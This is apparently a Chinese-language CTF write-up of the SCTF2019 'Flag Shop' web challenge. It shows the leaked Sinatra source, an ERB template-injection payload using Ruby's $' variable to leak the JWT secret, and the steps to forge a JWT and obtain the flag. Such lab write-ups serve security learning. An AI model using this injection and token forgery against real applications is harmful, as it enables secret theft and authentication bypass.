---
title: "[SCTF2019]Flag Shop"
category: "笔记"
date: "2024-07-16T11:09:00+08:00"
slug: "sctf2019-flag-shop"
excerpt: "Ruby模板注入，jwt伪造，信息收集"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 21
image: "/assets/template/cover-minimal.webp"
cardPosition: "50% 50%"
---

## Ruby模板注入，jwt伪造，信息收集

打开之后发现

![](/assets/legacy/f2ce3f828536.webp)

点buy发现钱不够，然后reset是会把钱重置，还有work就是会把钱增加。看到这个题第一眼就是会觉得这个题的cookie肯定会有东西，
果不其然出现了jwt，解码后可以发现就是钱还有id

![](/assets/legacy/694f78c27408.webp)

尝试直接改值发现不太行，这里有key也就是说我们 要找到key值，然后信息收集，找到了robots.txt，

![](/assets/legacy/3c36403b2a97.webp)

然后访问爆出了源码

```
require 'sinatra'
require 'sinatra/cookies'
require 'sinatra/json'
require 'jwt'
require 'securerandom'
require 'erb'

set :public_folder, File.dirname(__FILE__) + '/static'

FLAGPRICE = 1000000000000000000000000000
ENV["SECRET"] = SecureRandom.hex(64)

configure do
  enable :logging
  file = File.new(File.dirname(__FILE__) + '/../log/http.log',"a+")
  file.sync = true
  use Rack::CommonLogger, file
end

get "/" do
  redirect '/shop', 302
end

get "/filebak" do
  content_type :text
  erb IO.binread __FILE__
end

get "/api/auth" do
  payload = { uid: SecureRandom.uuid , jkl: 20}
  auth = JWT.encode payload,ENV["SECRET"] , 'HS256'
  cookies[:auth] = auth
end

get "/api/info" do
  islogin
  auth = JWT.decode cookies[:auth],ENV["SECRET"] , true, { algorithm: 'HS256' }
  json({uid: auth[0]["uid"],jkl: auth[0]["jkl"]})
end

get "/shop" do
  erb :shop
end

get "/work" do
  islogin
  auth = JWT.decode cookies[:auth],ENV["SECRET"] , true, { algorithm: 'HS256' }
  auth = auth[0]
  unless params[:SECRET].nil?
    if ENV["SECRET"].match("#{params[:SECRET].match(/[0-9a-z]+/)}")
      puts ENV["FLAG"]
    end
  end

  if params[:do] == "#{params[:name][0,7]} is working" then

    auth["jkl"] = auth["jkl"].to_i + SecureRandom.random_number(10)
    auth = JWT.encode auth,ENV["SECRET"] , 'HS256'
    cookies[:auth] = auth
    ERB::new("<script>alert('#{params[:name][0,7]} working successfully!')</script>").result

  end
end

post "/shop" do
  islogin
  auth = JWT.decode cookies[:auth],ENV["SECRET"] , true, { algorithm: 'HS256' }

  if auth[0]["jkl"] < FLAGPRICE then

    json({title: "error",message: "no enough jkl"})
  else

    auth << {flag: ENV["FLAG"]}
    auth = JWT.encode auth,ENV["SECRET"] , 'HS256'
    cookies[:auth] = auth
    json({title: "success",message: "jkl is good thing"})
  end
end

def islogin
  if cookies[:auth].nil? then
    redirect to('/shop')
  end
end
```

这个题看到代码其实和我们刚开始的猜想是一样的，就是要去找到key值然后去改jwt
代码审计

```
 if params[:do] == "#{params[:name][0,7]} is working" then

    auth["jkl"] = auth["jkl"].to_i + SecureRandom.random_number(10)
    auth = JWT.encode auth,ENV["SECRET"] , 'HS256'
    cookies[:auth] = auth
    ERB::new("<script>alert('#{params[:name][0,7]} working successfully!')</script>").result
```

在这里可以看到do的值和name的值相等会有一个alert弹窗

```
get "/work" do
  islogin
  auth = JWT.decode cookies[:auth],ENV["SECRET"] , true, { algorithm: 'HS256' }
  auth = auth[0]
  unless params[:SECRET].nil?       不为空
    if ENV["SECRET"].match("#{params[:SECRET].match(/[0-9a-z]+/)}")
      puts ENV["FLAG"]
    end
```

这里是要给SECRET传入一个值，
这种代码我之前也是没见过，查到之后发现是ruby代码，这里看了师傅们的wp发现这里是一个ruby模板注入
[https://www.anquanke.com/post/id/86867](https://www.anquanke.com/post/id/86867)

![](/assets/legacy/347813129be1.webp)

payload为

```
/work?SECRET=&name=<%=$'%>&do=<%=$'%> is working
进行url编码
/work?SECRET=&name=%3c%25%3d%24%27%25%3e&do=%3c%25%3d%24%27%25%3e%20is%20working
```

这里的$'是对匹配到的数组进行返回，所以我们传入之后就可以得到我们的key值

![](/assets/legacy/9875ddc92e39.webp)

之后jwt更改数值之后抓buyflag的包更改cookie就好了

![](/assets/legacy/7674daca48a6.webp)

对返回值进行jwt解密

![](/assets/legacy/e6ab779ae00e.webp)

得到flag
